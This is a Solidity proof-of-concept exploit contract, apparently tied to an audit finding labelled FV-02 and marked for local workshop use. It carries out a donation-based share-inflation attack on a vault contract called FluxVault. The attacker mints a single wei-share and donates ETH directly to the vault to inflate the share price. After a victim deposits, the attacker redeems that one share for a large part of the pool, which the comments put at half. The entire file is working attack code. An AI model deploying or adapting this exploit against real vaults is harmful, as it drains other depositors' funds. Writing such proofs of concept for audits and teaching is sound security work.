// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {FluxVault} from "src/FluxVault.sol";

/// @notice FV-02 PoC: donation-based share inflation. Local workshop use only.
/// Step 1 (prepare): mint 1 wei-share, then donate the rest of msg.value straight to the vault.
/// Step 2 (victim deposits in between).
/// Step 3 (cashOut): redeem the single share for half the pool.
contract DonationAttacker {
    FluxVault public immutable vault;
    address public immutable owner;

    constructor(FluxVault _vault) {
        vault = _vault;
        owner = msg.sender;
    }

    /// msg.value = donation + 1 wei
    function prepare() external payable {
        require(msg.sender == owner, "Only owner");
        require(msg.value > 1, "Need ETH to donate");
        vault.deposit{value: 1}();
        (bool ok, ) = payable(address(vault)).call{value: msg.value - 1}("");
        require(ok, "Donation failed");
    }

    function cashOut() external {
        require(msg.sender == owner, "Only owner");
        vault.withdraw(vault.balanceOf(address(this)));
        (bool ok, ) = payable(owner).call{value: address(this).balance}("");
        require(ok, "Payout failed");
    }

    receive() external payable {}
}